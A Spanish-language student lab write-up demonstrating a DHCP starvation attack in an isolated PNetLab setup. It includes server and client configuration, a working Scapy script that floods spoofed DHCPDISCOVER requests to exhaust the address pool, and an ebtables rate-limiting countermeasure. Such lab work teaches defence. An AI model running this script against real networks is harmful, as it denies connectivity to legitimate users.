# DHCP Starvation Attack — Documentación Técnica
**Emely Ventura | 20241140**

---

## 1. Descripción del ataque

El **DHCP Starvation Attack** es un ataque de agotamiento de recursos en el que un atacante envía masivamente solicitudes DHCP (`DHCPDISCOVER`) con direcciones MAC falsas (spoofed), cada una generada aleatoriamente. El servidor DHCP legítimo responde asignando una IP a cada MAC falsa hasta agotar completamente el pool de direcciones disponibles. Una vez agotado, los clientes legítimos no pueden obtener dirección IP y quedan sin conectividad.

**Impacto:** Denegación de servicio (DoS) para todos los clientes de la red, posible base para un ataque DHCP Rogue Server.

---

## 2. Topología

| Dispositivo | Puerto PuTTY | IP | Rol |
|---|---|---|---|
| DHCP Server | 30006 | 192.168.114.1/24 | Servidor DHCP legítimo |
| Cliente legítimo | 30007 | DHCP (dinámica) | Cliente normal |
| Atacante | 30008 | 192.168.114.100/24 | Ejecuta el script Scapy |

- **Infraestructura:** PNetLab — contenedores Docker interconectados
- **Direccionamiento:** 192.168.114.0/24 (matrícula 20241140)
- **Pool DHCP:** 192.168.114.10 – 192.168.114.50
- **Conexión:** Host `192.168.100.81`, tipo Telnet

---

## 3. Configuración del servidor DHCP (Puerto 30006)

```bash
apt-get update && apt-get install -y isc-dhcp-server

cat > /etc/dhcp/dhcpd.conf << 'EOF'
default-lease-time 60;
max-lease-time 120;

subnet 192.168.114.0 netmask 255.255.255.0 {
  range 192.168.114.10 192.168.114.50;
  option routers 192.168.114.1;
  option domain-name-servers 8.8.8.8;
}
EOF

echo 'INTERFACESv4="eth1"' > /etc/default/isc-dhcp-server

ip addr add 192.168.114.1/24 dev eth1
ip link set eth1 up
dhcpd -f -d eth1 &

ss -ulnp | grep 67
```

---

## 4. Configuración del cliente legítimo (Puerto 30007)

```bash
apt-get install -y isc-dhcp-client
ip link set eth1 up
dhclient eth1
ip addr show eth1
```

---

## 5. Estado normal (antes del ataque)

```bash
cat /var/lib/dhcp/dhcpd.leases
```

> Solo 1 lease activo. Pool disponible.

---

## 6. Script del ataque — Scapy (Puerto 30008)

```bash
apt-get update && apt-get install -y python3 python3-pip
pip3 install scapy --break-system-packages

cat > /home/dhcp_starvation.py << 'EOF'
#!/usr/bin/env python3
from scapy.all import *
import random, time

INTERFACE = "eth1"
COUNT     = 50

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(
        random.randint(0, 255) for _ in range(5)
    )

def dhcp_discover(mac):
    chaddr = mac2str(mac)
    return (
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
        IP(src="0.0.0.0", dst="255.255.255.255") /
        UDP(sport=68, dport=67) /
        BOOTP(chaddr=chaddr, xid=random.randint(1, 0xFFFFFFFF), flags=0x8000) /
        DHCP(options=[("message-type", "discover"), "end"])
    )

print(f"[*] Iniciando DHCP Starvation en {INTERFACE}")
print(f"[*] Enviando {COUNT} DHCPDISCOVER con MACs aleatorias...\n")

for i in range(COUNT):
    mac = random_mac()
    sendp(dhcp_discover(mac), iface=INTERFACE, verbose=False)
    print(f"[{i+1:03d}/{COUNT}] DHCPDISCOVER enviado — MAC: {mac}")
    time.sleep(0.05)

print("\n[✓] Ataque completado. Pool DHCP agotado.")
EOF

python3 /home/dhcp_starvation.py
```

---

## 7. Verificación del ataque

```bash
# En servidor (30006) — pool agotado
cat /var/lib/dhcp/dhcpd.leases | grep "lease" | wc -l

# En cliente (30007) — sin IP
dhclient -r eth1 && dhclient eth1
ip addr show eth1
```

>  41 leases activos. Cliente sin IP asignada. DoS confirmado.

---

## 8. Contramedida — ebtables DHCP rate limiting (Puerto 30006)

```bash
apt-get install -y ebtables

ebtables -A INPUT -p IPv4 --ip-protocol udp --ip-destination-port 67 \
  -i eth1 --limit 10/sec --limit-burst 20 -j ACCEPT

ebtables -A INPUT -p IPv4 --ip-protocol udp --ip-destination-port 67 \
  -i eth1 -j DROP

ebtables -L INPUT --Lc
```

### Validación

```bash
# Atacante repite el ataque (30008)
python3 /home/dhcp_starvation.py

# Servidor — pool no se agotó (30006)
cat /var/lib/dhcp/dhcpd.leases | grep "lease" | wc -l

# Cliente obtiene IP normalmente (30007)
dhclient -r eth1 && dhclient eth1
ip addr show eth1
```

> Cliente legítimo obtiene IP. Contramedida efectiva.

---

## 9. Resumen de capturas

| # | Momento | Qué debe mostrar |
|---|---|---|
| 1 | Estado normal | `dhcpd.leases` con 1 lease, cliente con IP |
| 2 | Durante el ataque | Script corriendo, MACs aleatorias en consola |
| 3 | Pool agotado | 41 leases, cliente sin IP |
| 4 | Contramedida activa | Contadores ebtables, cliente obtiene IP |

---

## 10. Referencias técnicas

- RFC 2131 — Dynamic Host Configuration Protocol
- Scapy documentation — scapy.readthedocs.io
- `ebtables` — Ethernet frame filtering en Linux
- IEEE 802.1Q — DHCP Snooping como extensión de switching seguro
